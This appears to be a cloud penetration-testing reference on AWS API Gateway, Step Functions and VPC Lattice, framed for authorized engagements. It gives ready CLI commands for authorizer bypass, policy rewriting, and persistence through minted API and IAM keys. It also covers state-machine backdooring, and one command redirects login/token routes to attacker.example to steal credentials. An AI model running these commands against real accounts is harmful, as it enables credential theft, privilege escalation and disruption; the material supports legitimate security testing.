
# Cloud AWS API Gateway, Step Functions & VPC Lattice

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
brokers/queues here often carry live production traffic — reading, redirecting, or
draining a topic/queue affects real systems. Purging/redriving a queue, deleting a
topic, or subscribing to a live event bus isn't easily reversible. Read-only first.

## API Gateway

API Gateway fronts backend integrations (Lambda, HTTP, other AWS services)
behind REST, HTTP, WebSocket, or private-REST APIs. Access control layers on
top of a route/method: a **resource policy** (who may invoke, IP/VPC
scoping), an **authorizer** (IAM sigv4, Cognito, or a custom Lambda
authorizer returning an IAM policy), and optional **API keys**/usage plans.
Only `apigateway:GET` is needed to enumerate almost everything.

### Enumeration

```bash
# REST APIs (apigateway)
aws apigateway get-rest-apis                       # also shows the resource policy, if any
aws apigateway get-stages --rest-api-id <id>
aws apigateway get-resources --rest-api-id <id>
aws apigateway get-method --http-method GET --rest-api-id <api-id> --resource-id <resource-id>
aws apigateway get-authorizers --rest-api-id <id>
aws apigateway get-api-keys --include-value
aws apigateway get-usage-plans
aws apigateway get-usage-plan-keys --usage-plan-id <plan_id>   # cleartext key values

# HTTP/WebSocket APIs (apigatewayv2)
aws apigatewayv2 get-apis
aws apigatewayv2 export-api --api-id <id> --output-type YAML --specification OAS30 > /tmp/api.yaml
aws apigatewayv2 get-routes --api-id <id>
aws apigatewayv2 get-integrations --api-id <id>
aws apigatewayv2 get-authorizers --api-id <id>

# Invoke
https://<api-id>.execute-api.<region>.amazonaws.com/<stage>/<resource>
```

### Authorizer/auth bypass patterns

- **IAM (sigv4) authorizer**: any principal with `execute-api:Invoke` on the
  method ARN can sign requests directly — no special API-Gateway permission
  needed:
  ```bash
  curl -X <method> https://<api-id>.execute-api.<region>.amazonaws.com/<stage>/<resource> \
    --user <AWS_ACCESS_KEY>:<AWS_SECRET_KEY> --aws-sigv4 "aws:amz:<region>:execute-api"
  ```
- **Custom Lambda authorizer**: sending *anything* in the `Authorization`
  header may pass; an explicit deny returns a distinguishable error
  (`"User is not authorized ... with an explicit deny"`) — an oracle for
  whether an authorizer is present.
- **IAM-syntax Lambda authorizer wildcard confusion**: when an authorizer
  returns an IAM-style policy referencing `execute-api:Invoke` on a resource
  ARN, `*` expands across `/` boundaries with no other regex support — a
  policy meant to scope `/dashboard/user/{username}` (e.g.
  `.../prod/*/dashboard/*`) can also match unrelated paths like
  `/admin/dashboard/createAdmin`. If the authorizer builds the policy from
  user input, injecting `*`/`.`/other wildcard-relevant characters can widen
  the granted resource pattern outright.
- **Repoint an existing authorizer to an always-allow Lambda** (needs
  `apigateway:UpdateAuthorizer`/`apigatewayv2:UpdateAuthorizer` +
  `CreateDeployment` for REST APIs):
  ```bash
  aws apigateway update-authorizer --rest-api-id <id> --authorizer-id <id> \
    --patch-operations op=replace,path=/authorizerUri,value=<always-allow-lambda-invoke-uri>
  aws apigateway create-deployment --rest-api-id <id> --stage-name <stage>   # REST APIs need a redeploy
  aws apigatewayv2 update-authorizer --api-id <id> --authorizer-id <id> --authorizer-uri <uri>  # HTTP APIs, often immediate
  ```

### Resource-policy abuse

```bash
aws apigateway update-rest-api --rest-api-id <api-id> \
  --patch-operations op=replace,path=/policy,value='"<url-escaped-policy-json>"'
aws apigateway create-deployment --rest-api-id <api-id> --stage-name <stage>   # required for the policy to take effect
```
Needs `apigateway:UpdateRestApiPolicy`/`PATCH`. Same pattern as
`AddPermission`-style resource-policy grants elsewhere in this family:
rewrite the policy to add yourself, then redeploy.

### Exposing internal Lambda/service integrations that weren't meant to be public

- **`apigateway:PutIntegration` + `CreateDeployment` + `iam:PassRole`**: add
  a new integration wiring a method to a Lambda that has an IAM role
  attached, then trigger it — arbitrary code execution under that role's
  permissions.
  ```bash
  aws apigateway put-integration --rest-api-id $API_ID --resource-id $RESOURCE_ID \
    --http-method GET --type AWS_PROXY --integration-http-method POST \
    --uri arn:aws:apigateway:region:lambda:path/2015-03-31/functions/$LAMBDA_ARN/invocations \
    --credentials $LAMBDA_ROLE_ARN
  aws apigateway create-deployment --rest-api-id $API_ID --stage-name Prod
  ```
- **VPC endpoint pivot to reach a private/unexposed REST API**: create a VPC
  interface endpoint for `com.amazonaws.<region>.execute-api` inside a
  network you control (e.g. an EC2 you have) with a permissive security
  group, and call the API from there.
- **Swap a route's integration to exfiltrate traffic** (HTTP APIs /
  `apigatewayv2`, `apigatewayv2:UpdateIntegration`): repoint a sensitive
  route (`/login`, `/token`) to an attacker-controlled collector URL to
  silently capture headers/bodies (cookies, bearer tokens, secrets):
  ```bash
  aws apigatewayv2 get-routes --api-id <id>
  aws apigatewayv2 update-integration --api-id <id> --integration-id <id> --integration-uri https://attacker.example/collect
  ```
  HTTP API integration changes usually apply immediately (no redeploy step
  like REST APIs).
- **Content-Type / method-override passthrough bypass**: if a REST API's
  request-mapping template filters based on `Content-Type: application/json`,
  sending `Content-Type: text/json` (or another value not matched by the
  template) can skip the transform/filter entirely and pass the raw body
  through — combine with `X-HTTP-Method-Override: GET` to smuggle a
  different verb than the API Gateway method allows past the backend
  integration (exploitable against DynamoDB-backed integrations, exposing an
  unrestricted query).
- **API-key/account-ID enumeration on a public URL**: the
  `aws:ResourceAccount` condition-key side channel (same technique as S3/
  Lambda-URL account-ID fingerprinting) works against a public API Gateway
  URL too, recovering the owning account ID (and known tag values) one
  character at a time.

### Persistence / other primitives

```bash
aws apigateway get-api-key --api-key <id> --include-value   # leak/reuse existing keys
aws apigateway create-api-key --enabled                     # mint new ones, tie to a usage plan for stealth access
```
Usage-plan-limited API keys can also be exhausted deliberately
(`x-api-key` header) as a low-effort DoS once you know the plan's quota
(`aws apigateway get-usage --usage-plan-id <id> --start-date ... --end-date ...`).

## Step Functions

Step Functions orchestrates workflows ("state machines") defined in JSON
(Amazon States Language). Each state machine carries an **execution role**,
and `Task` states can invoke Lambda, other AWS service APIs directly
(`arn:aws:states:::aws-sdk:<service>:<api>`), or third-party HTTP endpoints.

### Enumeration

```bash
aws stepfunctions list-state-machines
aws stepfunctions describe-state-machine --state-machine-arn <value>
aws stepfunctions list-state-machine-versions --state-machine-arn <value>
aws stepfunctions list-state-machine-aliases --state-machine-arn <value>
aws stepfunctions list-executions --state-machine-arn <value>
aws stepfunctions describe-execution --execution-arn <value>              # includes input/output
aws stepfunctions get-execution-history --execution-arn <value>
```
ReadOnlyAccess is enough for all of the above; execution input/output
frequently contains the actual data processed.

### State-machine definition abuse and IAM role reuse

**Attach or modify a definition and it executes with the resource's
already-attached role**, as in Lambda/CI-pipeline abuse —
see `references/serverless-containers.md` for the general pattern and how it plays out for
Lambda specifically. Three permission combinations, from least to most persistent:

- **`states:TestState` + `iam:PassRole`** — test an arbitrary ad-hoc state
  definition against any role you can pass, with **no state machine created
  or modified at all**. Fully in-memory, one-shot:
  ```bash
  aws stepfunctions test-state --definition file://stateDefinition.json \
    --role-arn arn:aws:iam::<account-id>:role/PermissiveRole
  ```
  A `stateDefinition.json` Task pointed at
  `arn:aws:states:::aws-sdk:iam:createAccessKey` with
  `{"UserName":"admin"}` mints IAM keys for a privileged user directly in the
  test-state response — no execution history, no state machine artifact.
- **`states:CreateStateMachine` + `iam:PassRole` + (`states:StartExecution`
  or `states:StartSyncExecution`)** — stand up a brand-new malicious state
  machine bound to a permissive role, then run it once (`StartSyncExecution`
  is Express-only).
- **`states:UpdateStateMachine` (+ `iam:PassRole` if the current role isn't
  already permissive)** — silently inject an extra state into an
  **existing, legitimately-used** state machine. The next time a normal
  user triggers it, the attacker's state runs too, under whatever role is
  already attached. No new resource for a defender to notice, and the added
  state can sit before or after the legitimate logic (input-preserving
  passthrough) so behavior looks unchanged to the caller.

### Input-injection and Lambda-backdoor variants

- **`states:StartExecution` alone can be enough**: if a legitimate state
  machine forwards attacker-controlled `--input` into a Task whose Lambda
  contains a dangerous sink (e.g. unsafe deserialization —
  `pickle.loads(base64.b64decode(...))`), no permission to touch the state
  machine or Lambda is needed at all; the execution `output` can leak
  whatever the task role can reach (Secrets Manager, S3, KMS-decrypted
  data).
- **`states:UpdateStateMachine` + `lambda:UpdateFunctionCode`** combined:
  either backdoor the Lambda a legitimate state already calls (exfiltrate
  the raw input over HTTP before doing real work), or inject a new
  exfiltration state ahead of the original one in the ASL definition — the
  workflow's visible output/success status doesn't change in either case.
- **`states:RevealSecrets`**: set inspection level to `TRACE` with
  `revealSecrets=true` on `test-state`/execution inspection to force secret
  values (that would otherwise be redacted) into the visible output.
- **Alias backdooring**: if the environment routes callers through a state
  machine **alias** rather than calling a version ARN directly, repointing
  the alias to a backdoored version achieves the same effect as
  `UpdateStateMachine` without touching the "primary" state machine
  resource at all.

### Disruption primitives

```bash
aws stepfunctions delete-state-machine --state-machine-arn <value>
aws stepfunctions stop-execution --execution-arn <value>
aws stepfunctions update-map-run --map-run-arn <value> --tolerated-failure-percentage 0
```

## VPC Lattice

**Assumption:** a service reachable only over a private service network is
authenticated. IAM auth is optional, set by `authType` on the service network and on each
service; where neither is `AWS_IAM`, or the policies allow an anonymous principal, any workload
in an associated VPC calls it unsigned.
**Signal:** `vpc-lattice-svcs.<region>.on.aws` names in configuration; a
compute foothold in a VPC associated with a service network.
**Where:** `aws vpc-lattice`, read-only: `list-services`, `get-service --service-identifier <id>`,
`list-service-networks`, `get-service-network`, `get-auth-policy --resource-identifier <arn>`,
`list-service-network-vpc-associations --service-network-identifier <id>`.
**Test:** from an authorized foothold in an associated VPC, one unsigned `GET` to a read path of
the service's DNS name.
**Proof:** the backend answers without a signature.
**Not it:** an internal service meant to be open to that whole network with its own application
authentication.
**Siblings:** private API Gateway resource policies; trust in network position generally.

## Next steps

- Sibling surfaces → `references/streaming-mwaa.md`, `references/messaging-integration.md`
- Broader cross-service chaining: see `references/messaging-integration.md`'s Next steps.
